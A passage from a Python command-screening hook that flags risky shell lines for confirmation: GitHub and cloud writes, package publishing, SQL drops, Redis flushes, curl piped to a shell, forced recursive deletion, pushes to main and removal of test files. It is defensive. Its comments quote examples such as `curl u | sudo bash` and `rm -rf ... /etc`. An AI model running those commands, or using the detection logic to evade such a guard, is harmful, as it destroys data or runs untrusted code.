    ("gh", ("release", "delete"), "publish", "gh-release-delete"), ("gh", ("pr", "merge"), "publish", "gh-pr-merge"),
    ("gh", ("workflow", "run"), "publish", "gh-workflow-run"), ("gh", ("run", "rerun"), "publish", "gh-run-rerun"),
    ("gh", ("secret", "set"), "publish", "gh-secret"), ("gh", ("secret", "delete"), "publish", "gh-secret"),
    ("gh", ("secret", "remove"), "publish", "gh-secret"), ("gh", ("variable", "set"), "publish", "gh-variable"),
    ("gh", ("variable", "delete"), "publish", "gh-variable"), ("gh", ("variable", "remove"), "publish", "gh-variable"),
    ("aws", ("s3", "rb"), "cloud", "aws-s3-rb"),
    ("npm", ("unpublish",), "publish", "npm-unpublish"), ("npm", ("deprecate",), "publish", "npm-deprecate")]
# Options whose value is the next word, per command, so the value is not read as a subcommand.
CLI_VALUE = {"docker": {"-H", "--host", "-c", "--context", "--config", "-l", "--log-level"}, "gh": {"-R", "--repo"},
             "aws": {"--profile", "--region", "--output", "--endpoint-url", "--color", "--ca-bundle", "--query",
                     "--cli-read-timeout", "--cli-connect-timeout"},
             "npm": PM_VALUE | {"--registry", "--tag", "--otp", "--access", "-w", "--workspace"},
             "pnpm": PM_VALUE | {"--registry", "--tag", "--otp", "--access"},
             "yarn": {"--cwd", "--registry", "--tag", "--otp", "--access"},
             "az": {"-n", "--name", "-g", "--resource-group", "--subscription", "-l", "--location", "--ids", "--query",
                    "-o", "--output"},
             "gcloud": {"--project", "--zone", "--region", "--format", "--filter", "--account", "--configuration"}}
# Commands whose dry run changes nothing, so it passes.
DRY_RUN = {"npm", "pnpm", "yarn", "cargo", "aws"}
DB_CLIENTS = {"psql", "mysql", "mariadb", "sqlite3"}
# Commands that run a command they are given in a container, a pod or on another host (`docker exec db psql`,
# `kubectl exec pod -- psql`, `ssh host "psql ..."`): a database client after one is run, wherever it stands.
REMOTE = {"docker", "podman", "nerdctl", "docker-compose", "kubectl", "oc", "ssh"}
# `drop` or `truncate` as a word of its own: not `dropbox`, `drop.sql`, `--add-drop-table`.
SQL_DROP = re.compile(r"(?<![\w.-])(?:drop|truncate)(?![\w.-])", re.I)
FETCHERS = {"curl", "wget"}
# A shell that reads its script from a pipe; `SHELL` is `$SHELL` once a view drops the `$`.
RUN_SHELL = re.compile(r"(ba|z|da|k|mk|a|c|tc)?sh|fish|SHELL")
RUN_INTERP = re.compile(r"python[0-9.]*|perl|ruby|node|php")
# `gh api` endpoints where a write merges, moves a ref, runs or reruns a workflow, or changes a secret or variable.
GH_API_WRITE = re.compile(r"(?:^|/)(?:pulls/[^/]+/merge|merges|git/refs(?:/.*)?|actions/workflows/[^/]+/dispatches"
                          r"|actions/(?:runs|jobs)/[^/]+/rerun(?:-failed-jobs)?|(?:[^?]*/)?(?:secrets|variables)(?:/[^/?]*)?)/?"
                          r"(?:\?.*)?$")
# GraphQL mutations that merge, approve or move a ref; a view drops the braces, so `mutation{mergePullRequest` is
# one word and only the end is bounded (`addPullRequestReviewThreadReply` is no review).
GH_GRAPHQL = re.compile(r"(?:mergePullRequest|enablePullRequestAutoMerge|addPullRequestReview|submitPullRequestReview"
                        r"|mergeBranch|updateRefs?|deleteRef)(?![A-Za-z])")
# `gh api` options whose value is the next word, so it is not read as the endpoint.
GH_API_VALUE = {"-X", "--method", "-H", "--header", "-f", "--raw-field", "-F", "--field", "--input", "-q", "--jq",
                "-t", "--template", "--hostname", "-p", "--preview", "--cache"}


def gh_request(rest):
    """(method, endpoint) of `gh api` (rest: the words after `gh`): the last `-X`/`--method`, upper-cased, else POST
    once a field or `--input` is given (gh's default), else GET; the endpoint without a leading `/`."""
    method, endpoint, k = None, "", rest.index("api") + 1
    for j, x in enumerate(rest):
        m = re.fullmatch(r"(-X|--method)=?(.*)", x)
        if m:
            method = m.group(2) or (rest[j + 1] if j + 1 < len(rest) else "")
    while k < len(rest):
        if rest[k].startswith("-"):
            k += 2 if rest[k] in GH_API_VALUE else 1
        else:
            endpoint = rest[k]
            break
    fields = any(re.match(r"(?:-[fF]|--field|--raw-field|--input)(?:=|$)|-[fF]\S", x) for x in rest)
    return (method or ("POST" if fields else "GET")).upper(), endpoint.lstrip("/")


def gh_api(rest):
    """The ask-log rule when `gh api` (rest: the words after `gh`) changes a remote, None for a read: any DELETE, or
    a PUT, POST or PATCH to a GH_API_WRITE endpoint, to a pull request's reviews with an APPROVE event, or to a
    repository with a visibility or private field."""
    method, endpoint = gh_request(rest)
    if method == "DELETE":
        return "gh-api-delete"
    if method not in ("PUT", "POST", "PATCH"):
        return None
    if GH_API_WRITE.search(endpoint):
        return "gh-api-write"
    if re.fullmatch(r"(?:.*/)?pulls/[^/]+/reviews(?:/[^/]+/events)?/?", endpoint) and any(
            x.lower() == "event=approve" for x in rest):
        return "gh-api-approve"
    if re.fullmatch(r"repos/[^/]+/[^/]+/?", endpoint) and any(x.split("=")[0] in ("visibility", "private") for x in rest):
        return "gh-repo-visibility"
    return None


def gh_mutates(line):
    """`gh api graphql` in command position (or after a runner) and a GH_GRAPHQL mutation in the same `&&` chain
    link: a view splits the query at its brackets, so the mutation name may sit in a segment of its own."""
    for chain in line.split("&&"):
        if not GH_GRAPHQL.search(chain):
            continue
        for seg in re.split(r"[;&|()`]", chain):
            words = [w for w in re.split(r"[ \t\n]+", seg) if w]
            if any(words[i].rsplit("/", 1)[-1] == "gh" and "api" in words[i + 1:] and "graphql" in words[i + 1:]
                   for i in exec_positions(words)):
                return True
    return False


def remote_names(words):
    """Base names of the words after a REMOTE command in command position: the command it runs elsewhere is among
    them. Empty when the segment has no REMOTE command."""
    for i in exec_positions(words):
        if words[i].rsplit("/", 1)[-1] in REMOTE:
            return {w.rsplit("/", 1)[-1] for w in words[i + 1:]}
    return set()


def run_positions(words, pos=None):
    """Command positions, plus the word past RUNNERS and their options (`pnpm exec npm publish`, `npx npm publish`).
    The runner's own position stays, so `pnpm publish` is still pnpm's."""
    out = []
    for i in starts(words) if pos is None else pos:
        out.append(i)
        j = i
        while j < len(words) and words[j].rsplit("/", 1)[-1] in RUNNERS:
            j += 1
            while j < len(words) and words[j].startswith("-"):
                j += 1
        if i < j < len(words):
            out.append(j)
    return out


# Runners that run the command they are given: (runner, the subcommand words that run it, empty when the runner
# itself does): `pnpm exec rm`, `npx rm`, `uv run rm`, `bundle exec rm`, `direnv exec . rm`, `op run -- rm`.
RUN_FORMS = {"npx": (), "bunx": (), "pnpx": (), "uvx": (), "dotenv": (), "pnpm": ("exec", "dlx"), "npm": ("exec", "x"),
             "yarn": ("exec", "dlx"), "bun": ("exec", "x"), "uv": ("run",), "poetry": ("run",), "pipenv": ("run",),
             "pdm": ("run",), "hatch": ("run",), "bundle": ("exec",), "mise": ("exec", "x"), "op": ("run",),
             "direnv": ("exec",), "corepack": (), "doppler": ("run",), "infisical": ("run",), "dotenvx": ("run",),
             "env-cmd": ()}
# Runner options whose value is the next word (`uv run --with x rm`, `yarn --cwd exec add`: `exec` is the value).
RUN_VALUE = PM_VALUE | {"--cwd", "--package", "--with", "--python", "--project", "--directory", "--env-file", "--from"}
# Options that take a value for some runners only (`npx -p pkg rm`, `dotenv -e .env rm`, but `uv run -v rm` is verbose
# and `poetry -v run` names the subcommand): the word after is a value and a command, unless it is the subcommand.
RUN_MAYBE = {"-p", "-e", "-v"}


def exec_positions(words, pos=None):
    """Command positions, plus the command a RUN_FORMS runner in command position runs: the first word past its
    subcommand and options (past the directory of `direnv exec`), the word after a RUN_MAYBE option among them, and
    the word after a later `--` (`mise x node@20 -- rm`). A word found so is checked as a runner in turn
    (`dotenv -- pnpm exec rm`)."""
    out = list(starts(words) if pos is None else pos)
    dash, nxt = len(words), [0] * (len(words) + 1)  # nxt[k]: the first `--` at or after k, by one backward pass
    nxt[-1] = dash
    for k in range(len(words) - 1, -1, -1):
        dash = k if words[k] == "--" else dash
        nxt[k] = dash

    def options(j, form, found):
        """The index past the options from j, each value skipped; a RUN_MAYBE value is added to found."""
        while j < len(words) and words[j].startswith("-") and words[j] != "--":
            j += 1
            if j < len(words) and words[j - 1] in RUN_VALUE:
                j += 1
            elif j < len(words) and words[j - 1] in RUN_MAYBE and words[j] not in form:
                found.append(j)
                j += 1
        return j

    todo, seen = list(out), set(out)
    while todo:
        i = todo.pop()
        form = RUN_FORMS.get(words[i].rsplit("/", 1)[-1])
        if form is None:
            continue
        found = []
        j = options(i + 1, form, found)
        if form:
            if j >= len(words) or words[j] not in form:
                continue
            j = options(j + 1, (), found)
            if words[i].rsplit("/", 1)[-1] == "direnv" and j < len(words) and words[j] != "--":
                j += 1
        if j < len(words) and words[j] == "--":
            j += 1
        for k in found + [j, nxt[min(j, len(words))] + 1]:
            if k < len(words) and k not in seen:
                seen.add(k)
                out.append(k)
                todo.append(k)
    return sorted(out)


def classes(words, pos=None):
    """(REASONS key, rule name) for a command from CLASSES or one of the cloud and redis forms below, in command
    position or after RUNNERS; None otherwise. A dry run of a DRY_RUN command passes, as does `--help`."""
    for i in run_positions(words, pos):
        name, rest = words[i].rsplit("/", 1)[-1], words[i + 1:]
        values = CLI_VALUE.get(name, ())
        # `--help` as a flag of its own prints help; as the value of an option (`--body --help`) it is text.
        if any(x == "--help" and (k == 0 or rest[k - 1] not in values) for k, x in enumerate(rest)):
            continue
        ops = [x for k, x in enumerate(rest) if not x.startswith("-") and (k == 0 or rest[k - 1] not in values)]
        flags = {x.split("=")[0] for x in rest if x.startswith("-")}
        # `--dry-run=false` and `--dry-run false` (npm reads the next word as the value) are no dry run; the last
        # occurrence wins, as in npm (`--dry-run --dry-run=false` publishes).
        off = ("false", "0", "no")
        runs = [x.split("=")[-1].lower() not in off if "=" in x
                else not (k + 1 < len(rest) and rest[k + 1].lower() in off)
                for k, x in enumerate(rest) if x.split("=")[0] in ("--dry-run", "--dryrun")]
        dry = bool(runs) and runs[-1]
        if name in DRY_RUN and dry:
            continue
        for cmd, sub, reason, rule in CLASSES:
            if name == cmd and tuple(ops[:len(sub)]) == sub:
                return reason, rule
        if name == "yarn" and ops[:1] == ["workspace"] and ops[2:3] == ["publish"]:
            return "publish", "npm-publish"
        if name == "aws" and ops[:2] == ["s3", "rm"] and "--recursive" in flags:
            return "cloud", "aws-s3-rm"
        if name == "aws" and ops[:2] == ["s3", "sync"] and "--delete" in flags:
            return "cloud", "aws-s3-sync-delete"
        if name == "aws" and ops[1:2] and re.match(r"(batch-)?(delete|terminate)-", ops[1]):
            return "cloud", "aws-delete"
        recursive = any(re.fullmatch(r"-[a-zA-Z]*[rR][a-zA-Z]*|--recursive", x) for x in rest)
        if name == "gsutil" and ("rb" in ops or ("rm" in ops and recursive)):
            return "cloud", "gsutil-rm"
        if name == "gcloud" and ops[:2] == ["storage", "rm"] and recursive:
            return "cloud", "gcloud-storage-rm"
        if re.fullmatch(r"python[0-9.]*", name) and rest[:3] == ["-m", "twine", "upload"]:
            return "publish", "twine-upload"
        if name == "gh" and ops[:1] == ["api"]:
            rule = gh_api(rest)
            if rule:
                return "publish", rule
        if name == "gh" and ops[:2] == ["pr", "review"] and flags & {"--approve", "-a"}:
            return "publish", "gh-pr-approve"
        if name == "gh" and ops[:2] == ["repo", "edit"] and "--visibility" in flags:
            return "publish", "gh-repo-visibility"
        if name == "gcloud" and "delete" in ops:
            return "cloud", "gcloud-delete"
        if name == "az" and any(x == "delete" or x.startswith("delete-") for x in ops):
            return "cloud", "az-delete"
        if name == "redis-cli" and any(x.upper() in ("FLUSHALL", "FLUSHDB") for x in rest):
            return "data", "redis-flush"
    return None


def drops_data(line):
    """A database client in command position, or run through a REMOTE command, and `DROP` or `TRUNCATE` as a word
    in the same `&&` chain link: the statement may sit in `-c`, after a `;` inside it, or come through a pipe. `&&`
    splits the line because a view keeps no quotes; SQL rarely holds `&&`, while `;` and `||` are common in it."""
    for chain in line.split("&&"):
        if not SQL_DROP.search(chain):
            continue
        for seg in re.split(r"[;&|()`]", chain):
            words = [w for w in re.split(r"[ \t\n]+", seg) if w]
            if any(words[i].rsplit("/", 1)[-1] in DB_CLIENTS for i in exec_positions(words)) or DB_CLIENTS & remote_names(words):
                return True
    return False


def flushes_redis(line):
    """`FLUSHALL` or `FLUSHDB` and `redis-cli` (in command position or after a REMOTE command) in one `&&` link, so
    a flush piped in (`echo FLUSHALL | redis-cli`, `... | docker exec -i cache redis-cli`) asks too."""
    for chain in line.split("&&"):
        if not re.search(r"(?<![\w.-])(?:flushall|flushdb)(?![\w.-])", chain, re.I):
            continue
        for seg in re.split(r"[;&|()`]", chain):
            words = [w for w in re.split(r"[ \t\n]+", seg) if w]
            if any(words[i].rsplit("/", 1)[-1] == "redis-cli" for i in exec_positions(words)) or "redis-cli" in remote_names(words):
                return True
    return False


def runs_download(line):
    """`curl` or `wget` in command position piped, directly or through other commands, into a shell in command
    position (`curl u | sudo bash`), or run inside `$(...)` or `<(...)` handed to a shell or `eval`
    (`sh -c "$(curl u)"`, `bash <(curl u)`). `||` is no pipe."""
    parts = re.split(r"([;&|()`])", line.replace("&&", ";").replace("||", ";").replace("|&", "|"))
    piped, before = False, []
    for k in range(0, len(parts), 2):
        words = [w for w in re.split(r"[ \t\n]+", parts[k]) if w]
        delim = parts[k - 1] if k else ""
        # `curl u | (sh)`: the bracket right after the pipe keeps the pipe.
        if delim != "|" and not (delim == "(" and not before):
            piped = False
        pos = exec_positions(words)
        names = [words[i].rsplit("/", 1)[-1] for i in pos]
        if piped and any(RUN_SHELL.fullmatch(n) for n in names):
            return True
        # An interpreter reading its program from the pipe: no argument, or `-`. `python3 -m json.tool` reads data.
        if piped and any(RUN_INTERP.fullmatch(words[i].rsplit("/", 1)[-1]) and words[i + 1:i + 2] in ([], ["-"])
                         for i in pos):
            return True
        if any(n in FETCHERS for n in names):
            last = before[-1] if before else ""
            runner = any(RUN_SHELL.fullmatch(n) or n in ("eval", "source", ".")
                         for n in [before[i].rsplit("/", 1)[-1] for i in starts(before)])
            # `$(curl u)` or a backquoted `` `curl u` `` handed to a shell's -c, `eval` or `<(...)`.
            if delim in ("(", "`") and runner and (last.endswith("<") or last == "eval" or re.fullmatch(r"-[a-zA-Z]*c[a-zA-Z]*", last)):
                return True
            piped = True
        before = words
    return False


# A test file of the project; one under node_modules/, vendor/ or .venv/ is a dependency's.
TEST_PATH = re.compile(r"^(?!(?:.*/)?(?:node_modules|vendor|\.venv)/).*?"
                       r"(?:(^|/)(tests?|__tests__|specs?)(/|$)|\.(test|spec|cy)\.[^/]+$|(^|/)test_[^/]*\.py$|_test\.go$)")
# A marker that skips or focuses a test (`it.skip(`, `.only(`, `@pytest.mark.skip`, vitest's `it.skipIf(`,
# Playwright's `test.fixme(`, Rust's `#[ignore]`); `model.fit(` is none.
SKIP_MARK = re.compile(r"\b(?:it|test|describe)\.(?:skip|skipIf|fixme)\(|(?<![\w.])(?:xit|xtest|xdescribe|fit|fdescribe)\(|"
                       r"\.only\(|@pytest\.mark\.(?:skip|xfail)|pytest\.skip\(|@unittest\.skip|@Disabled|@Ignore|\bt\.Skip|"
                       r"#\[ignore\b")
# A test runner's config, and the keys and options in it that leave tests out of the run (Jest, Playwright, Cypress,
# pytest). A bare `exclude` is no marker: ruff, mypy and Vite use it for other things.
TEST_CONFIG = re.compile(r"(^|/)(?:(?:jest|vitest|vite|playwright|cypress)\.config\.[cm]?[jt]s|pytest\.ini|tox\.ini|"
                         r"setup\.cfg|pyproject\.toml|conftest\.py|package\.json)$")
# pytest's `--ignore`/`--deselect` count on a line that names pytest or addopts, or as a quoted item of an addopts list;
# `flake8 --ignore` and `nodemon --ignore` are no test exclusion.
TEST_EXCLUDE = re.compile(r"(?m)\b(?:testPathIgnorePatterns|modulePathIgnorePatterns|testIgnore|excludeSpecPattern|"
                          r"collect_ignore(?:_glob)?|norecursedirs)\b"
                          r"|^(?:(?=[^\n]*(?:pytest|addopts))[^\n]*?|[ \t]*[\"'])--(?:ignore(?:-glob)?|deselect)(?![\w-])")


def drops_tests(words, pos=None):
    """`rm` or `git rm` of a test file, or `mv` of one to `.bak`, `.disabled` or `.skip`, in command position;
    a path in a temp directory is none."""
    pos = starts(words) if pos is None else pos
    for i in pos:
        name = words[i].rsplit("/", 1)[-1]
        args = [w for w in words[i + 1:] if not w.startswith("-") and not scratch(w)]
        if name == "rm" and any(TEST_PATH.search(a) for a in args):
            return True
        if name == "mv" and len(args) > 1 and re.search(r"\.(bak|disabled|skip)$", args[-1]) and any(
                TEST_PATH.search(a) for a in args[:-1]):
            return True
    return any(sub == "rm" and any(TEST_PATH.search(x) for x in rest if not x.startswith("-"))
               for sub, rest in git_subs(words, pos))


# Facts about the Bash line that a view no longer shows, set by main() before the scan: the hook's cwd, whether the
# command names `$TMPDIR` (a view drops `$`, so `$TMPDIR/x` reads `TMPDIR/x`) and whether it changes directory.
LINE = {"cwd": None, "tmpdir": False, "cd": True, "vars": True, "pushvar": True, "elsewhere": True, "pushcfg": True}
# The only `$TMPDIR` forms that name the temp root: `$TMPDIR` or `${TMPDIR}` followed by `/` or the word's end (in
# the JSON-escaped command a closing quote or a break reads `\"`, `\n`, `\t`, `\r`). `${TMPDIR/a/b}`, `${TMPDIR:-x}`,
# `$TMPDIR:h` or `${TMPDIR}\..` count as any other expansion.
TMPDIR_REF = re.compile(r"\$(?:TMPDIR|\{TMPDIR\})(?=[/\s'\";&|()<>`]|\\[\"ntr]|$)")
# A push whose own command (up to `;`, `&`, `|` or a JSON `\n`; a `\`-newline continuation joins) holds `$` or a
# backquote: the views drop `$`, so its refspec cannot be read.
PUSH_VAR = re.compile(r"\bpush\b(?:[^;&|\\$`]|\\(?!n))*[$`]")
# A file-descriptor copy (`2>&1`, `>&2`, `<&0`, `2>&-`): one redirect word whose target is attached.
FD_DUP = re.compile(r"(\d*[<>])&(\d+-?|-)(?=[\s;&|()`]|$)")
# A redirect or pipe holding `&` left after FD_DUP (`&>`, `>& file`, `|&`): it splits an rm's words, so it asks.
AMP_REDIRECT = re.compile(r"[<>]&|&>|\|&")
# Commands that hand an `rm` after them operands the line does not show (stdin, `:::` lists, find's matches).
FEEDERS = {"xargs", "parallel", "-exec", "-execdir"}
# Dependency and build directories a tool regenerates: `rm -rf` of one inside the working directory passes when git
# ignores it (regen_ignored()).
REGEN = {"node_modules", ".venv", "dist", "build", ".next", "target", "__pycache__"}
REDIRECT_WORD = re.compile(r"\d*(?:>>?|<<?|>\||<>)&?|&>>?")


def temp_roots():
    """Realpaths of the temp roots: /tmp, /var/tmp, and $TMPDIR when its realpath lies strictly inside one of those or
    inside macOS's per-user `/var/folders`. A project's settings `env` block reaches the hook's environment, so a
    TMPDIR anywhere else (a project's parent, `~/Documents`, `$HOME`) would make the paths under it scratch."""
    roots = {os.path.realpath(r) for r in ("/tmp", "/var/tmp")}
    t = os.environ.get("TMPDIR") or ""
    if os.path.isabs(t):
        r = os.path.realpath(t).rstrip("/")
        trusted = roots | {os.path.realpath("/var/folders")}
        if any(r.startswith(b.rstrip("/") + "/") for b in trusted):
            roots.add(r)
    return roots - {"/"}


def disposable(op):
    """An `rm -rf` operand that may go without a question: strictly inside a temp root (temp_roots()), or a REGEN
    directory inside the working directory that git ignores (regen_ignored()). Never with a glob, `..` or `~`, never the working directory or one that
    holds it; symlinks are resolved, so a link that leads out of a temp root or the project asks. A relative operand
    needs the hook's cwd and a line without `cd`. A line with any other expansion (`$X`, `${X}`, `$(…)`, a backquote)
    passes nothing: the views drop `$`, so `/tmp/$X` would read `/tmp/X` while X may be empty or `../..`."""
    if not op or LINE["vars"] or re.search(r"[*?\[\]~]|(^|/)\.\.(/|$)", op):
        return False
    cwd = LINE["cwd"]
    here = os.path.realpath(cwd) if isinstance(cwd, str) and os.path.isabs(cwd) and os.path.isdir(cwd) else None
    if op == "TMPDIR" or op.startswith("TMPDIR/"):
        t = os.environ.get("TMPDIR") or ""
        if not (LINE["tmpdir"] and os.path.isabs(t)):
            return False
        p = t + op[len("TMPDIR"):]
    elif os.path.isabs(op):
        p = op
    elif here and not LINE["cd"]:
        p = os.path.join(here, op)
    else:
        return False
    real, roots = os.path.realpath(p), temp_roots()
    if real in roots or (here and (here + "/").startswith(real.rstrip("/") + "/")):  # a root, cwd or above it
        return False
    inside = bool(here) and real.startswith(here + "/")
    if not inside and any(real.startswith(r + "/") for r in roots):
        return True
    return inside and os.path.basename(os.path.normpath(p)) in REGEN and regen_ignored(real)


def regen_ignored(real):
    """A REGEN directory (real: its resolved path) that the repository holding it ignores and that holds no tracked
    file, so a tracked `build/` or `dist/` is source and asks. The repository is the one at or above the nearest
    existing ancestor, so a nested checkout that the outer one ignores answers for its own files. Outside a
    repository, or when git fails or runs out of time (git_timeout(), IGNORE_MAX), the answer is False: this is a
    pass exception, so doubt asks."""
    d = os.path.dirname(real)
    while d != os.path.dirname(d) and not os.path.isdir(d):
        d = os.path.dirname(d)
    root = toplevel(d)
    if not root or not real.startswith(root + "/"):
        return False
    rel = real[len(root) + 1:]
    if not git_ignored(root, rel):
        return False
    code, out = devos().run_git("-C", root, "ls-files", "--cached", "-z", "--", rel, timeout=git_timeout())
    return code == 0 and not out


def removes_line(line, fed):
    """removes() over a view, with each FD_DUP redirect kept as one word, so `rm -rf /tmp/x 2>&1 /etc` shows `/etc`
    as an operand. A piece of the line (between `;`, `&&`, `||`, parentheses and backquotes) that still holds an
    AMP_REDIRECT asks for any `rm -rf` in it: `rm -rf /tmp/x &> /dev/null /etc` splits at that `&`."""
    for piece in re.split(r";|&&|\|\||[()`]", FD_DUP.sub(r"\1\2", line)):
        closed = AMP_REDIRECT.search(piece) is not None
        for seg in re.split(r"[&|]", piece):
            words = [w for w in re.split(r"[ \t\n]+", seg) if w]
            if words and removes(words, set(exec_positions(words)), fed, closed):
                return True
    return False


def removes(words, at, fed, closed=False):
    """`rm` in command position (any word, with text fed to a shell) with a recursive and a force flag, unless every
    operand is disposable(); a bare `rm -rf` (`xargs rm -rf`) asks. The operands run to the next `rm` or the segment's
    end, past redirects (`2>/dev/null`); after `--` every word is an operand, so `rm -- -rf` is no force. After a
    FEEDERS word (`xargs rm -rf /tmp/x`) the operands are unknown, so it asks; closed (removes_line()) asks too."""
    found = [i for i, x in enumerate(words) if (i in at or fed) and re.search(r"(^|/)rm$", x)]
    for n, i in enumerate(found):
        rec = rmf = ended = skip = False
        ops = []
        for x in words[i + 1:found[n + 1] if n + 1 < len(found) else len(words)]:
            if skip:
                skip = False
            elif not ended and x == "--":
                ended = True
            elif REDIRECT_WORD.match(x):
                skip = REDIRECT_WORD.fullmatch(x) is not None  # the operator alone: its target is the next word
            elif not ended and x.startswith("-") and len(x) > 1:
                rec = rec or long(x, "--recursive") or re.fullmatch(r"-[a-zA-Z]*[rR][a-zA-Z]*", x) is not None
                rmf = rmf or long(x, "--force") or re.fullmatch(r"-[a-zA-Z]*f[a-zA-Z]*", x) is not None
            else:
                ops.append(x)
        fed_ops = any(w.rsplit("/", 1)[-1] in FEEDERS for w in words[:i])
        if rec and rmf and (closed or fed_ops or not (ops and all(safe(disposable, o) for o in ops))):
            return True
    return False


DEFAULT_BRANCHES = {"main", "master", "development", "dev"}
# `git push` options whose value is the next word, so it is neither the remote nor a refspec.
PUSH_VALUE = {"--repo", "-o", "--push-option", "--receive-pack", "--exec"}
BRANCH = {}


def push_dir(dirs=()):
    """The hook's cwd, or the directory a `git -C` chain (dirs) leads to from it; None without an absolute cwd."""
    cwd = LINE["cwd"]
    if not (isinstance(cwd, str) and os.path.isabs(cwd)):
        return None
    d = cwd
    for x in dirs:
        d = os.path.join(d, os.path.expanduser(x))
    return os.path.normpath(d)


def current_branch(dirs=()):
    """The branch checked out in push_dir(dirs), from one bounded git call per directory; None when there is no cwd,
    no repository, a detached HEAD or git fails."""
    d = push_dir(dirs)
    if d is None:
        return None
    if d not in BRANCH:
        BRANCH[d] = None
        if os.path.isdir(d):
            code, out = devos().run_git("-C", d, "symbolic-ref", "--short", "-q", "HEAD", timeout=git_timeout())
            BRANCH[d] = out.decode("utf-8", "replace").strip() if code == 0 else None
    return BRANCH[d]


PUSH_MODE = {}
UPSTREAM_MODES = {"upstream", "tracking"}


def git_out(d, *args):
    """The stripped stdout of one bounded git call in d (git_timeout()), "" when it fails."""
    code, out = devos().run_git("-C", d, *args, timeout=git_timeout())
    return out.decode("utf-8", "replace").strip() if code == 0 else ""


def push_mode(dirs=()):
    """push.default of the repository at push_dir(dirs), lower case; "" when unset, outside a repository or when git
    fails. One git call per directory."""
    d = push_dir(dirs)
    if d is None or not os.path.isdir(d):
        return ""
    if d not in PUSH_MODE:
        PUSH_MODE[d] = git_out(d, "config", "--get", "push.default").lower()
    return PUSH_MODE[d]


def upstream_default(branch, dirs=()):
    """Under push.default `upstream` (or its old name `tracking`), the push of branch without a destination goes to
    its upstream (`branch.<name>.merge`), checked out or not: True when that is a DEFAULT_BRANCHES branch."""
    if not branch or push_mode(dirs) not in UPSTREAM_MODES:
        return False
    merge = git_out(push_dir(dirs), "config", "--get", "branch.%s.merge" % branch)
    return re.sub(r"^refs/heads/", "", merge) in DEFAULT_BRANCHES


def matching_default(dirs=()):
    """Under push.default `matching`, a push without a refspec updates every branch that exists locally and on the
    remote: True when a DEFAULT_BRANCHES branch exists as both `refs/heads/<b>` and `refs/remotes/<remote>/<b>`."""
    if push_mode(dirs) != "matching":
        return False
    names = sorted(DEFAULT_BRANCHES)
    refs = git_out(push_dir(dirs), "for-each-ref", "--format=%(refname)",
                   *(["refs/heads/" + b for b in names] + ["refs/remotes/*/" + b for b in names])).split()
    local = {r[len("refs/heads/"):] for r in refs if r.startswith("refs/heads/")}
    remote = {r.rsplit("/", 1)[1] for r in refs if r.startswith("refs/remotes/")}
    return bool(local & remote)


def pushes_default(rest, dirs=()):
    """`git push` (rest: the words after `push`) that updates or deletes a DEFAULT_BRANCHES branch: a refspec whose
    destination is one (`main`, `HEAD:main`, `feat:main`, `refs/heads/main`, `:main`, `--delete origin main`),
    `--all`/`--branches`, or no refspec or `HEAD` while the pushed repository (cwd, or where its `git -C` dirs
    lead) has one checked out. A refspec the view cannot pin asks too: one with `*`, a bare `:` (matching branches),
    any push whose own command holds `$` or a backquote (LINE["pushvar"]: the view dropped them), and a no-refspec or
    `HEAD` push on a line with `cd`, `--git-dir` or `--work-tree` (LINE["elsewhere"]), whose repository the hook
    cannot tell. `heads/main` and `main^{}` read `main`. A dry run (`-n`,
    `--dry-run`, not an option's value as in `-o -n`) and a tags-only push pass. push.default can send a push
    elsewhere: with no refspec, `upstream`/`tracking` pushes the checked-out branch to its upstream and `matching`
    every branch on both sides (upstream_default(), matching_default()); a refspec without `:` other than `HEAD`
    (`git push origin feat`) goes to that branch's upstream under `upstream` too. A `push.default` on the line
    (`git -c push.default=… push`, LINE["pushcfg"]) cannot be read, so such a push asks. A git failure there is no
    hit: the checks before it already ran."""
    ops, flags, k = [], [], 0
    while k < len(rest):
        x = rest[k]
        k += 2 if x in PUSH_VALUE else 1
        (flags if x.startswith("-") else ops).append(x)
    if any(long(x, "--dry-run") or short(x, "n") for x in flags):
        return False
    if any(x in ("--all", "--branches") for x in flags) or LINE["pushvar"]:
        return True
    refs = ops[1:]
    if not refs and any(x == "--tags" for x in flags):
        return False
    for ref in refs or [None]:
        if ref is None:  # no refspec: push.default decides where the checked-out branch goes
            if LINE["elsewhere"] or LINE["pushcfg"]:
                return True
            dst = safe(current_branch, tuple(dirs)) or ""
            if (dst in DEFAULT_BRANCHES or safe(upstream_default, dst, tuple(dirs))
                    or safe(matching_default, tuple(dirs))):
                return True
            continue
        if "*" in ref or ref.lstrip("+") == ":":
            return True
        parts = ref.lstrip("+").rsplit(":", 1)
        dst = re.sub(r"(\^\{?\}?)+$", "", parts[-1])
        dst = re.sub(r"^(refs/)?heads/", "", dst)
        if dst == "HEAD":
            if LINE["elsewhere"]:  # `cd`, `--git-dir`, `--work-tree`: cwd's branch may not be the one pushed
                return True
            dst = safe(current_branch, tuple(dirs)) or ""
        elif len(parts) == 1 and (LINE["pushcfg"] or safe(upstream_default, dst, tuple(dirs))):
            return True  # `git push origin feat` under push.default=upstream goes to feat's upstream
        if dst in DEFAULT_BRANCHES:
            return True
    return False


def scan_cost(line):
    """What scan() will spend on this view: each check walks a segment's words once per command-position word
    (exec_positions: a runner adds the command it runs). Linear to compute, so a command built to outlast the hook
    timeout is caught before the scan starts. With text fed to a shell (shell_fed()) every word is a position."""
    total, fed = 0, shell_fed(line)
    for seg in re.split(r"[;&|()`]", line):
        words = [w for w in re.split(r"[ \t\n]+", seg) if w]
        total += (len(words) if fed else len(exec_positions(words))) * len(words)
    return total


# Commands that may run text they are given as code (`echo "npm i x" | sh`, `ssh host "npm i x"`), with RUN_SHELL,
# RUN_INTERP and REMOTE.
TEXT_RUNNERS = {"eval", "source", ".", "xargs", "parallel", "su", "script", "trap", "alias"}
# Commands that run git hooks, directly or through a package script (`pnpm commit --no-verify`).
HOOK_RUNNERS = {"git", "pre-commit", "prek", "lefthook", "husky", "npm", "pnpm", "yarn", "bun", "npx"}


def git_runs(words, pos):
    """A git command in pos that runs a command it is given: `rebase -x`/`--exec`, `bisect run`, `submodule foreach`."""
    for sub, rest in git_subs(words, pos):
        if (sub == "rebase" and any(w in ("-x", "--exec") or w.startswith("--exec=") for w in rest)) or (
                sub == "bisect" and rest[:1] == ["run"]) or (sub == "submodule" and "foreach" in rest):
            return True
    return False


def feeds(names):
    """Among the base names of a line's command-position words, one that may run text as code: a shell, an
    interpreter, a REMOTE or a TEXT_RUNNERS command. A line with one is scanned word by word, wherever a word stands."""
    return any(RUN_SHELL.fullmatch(n) or RUN_INTERP.fullmatch(n) or n in REMOTE or n in TEXT_RUNNERS for n in names)


def shell_fed(line):
    """A shell in command position that reads its script from a pipe (`echo "rm -rf x" | sh`, `|&`, also inside a
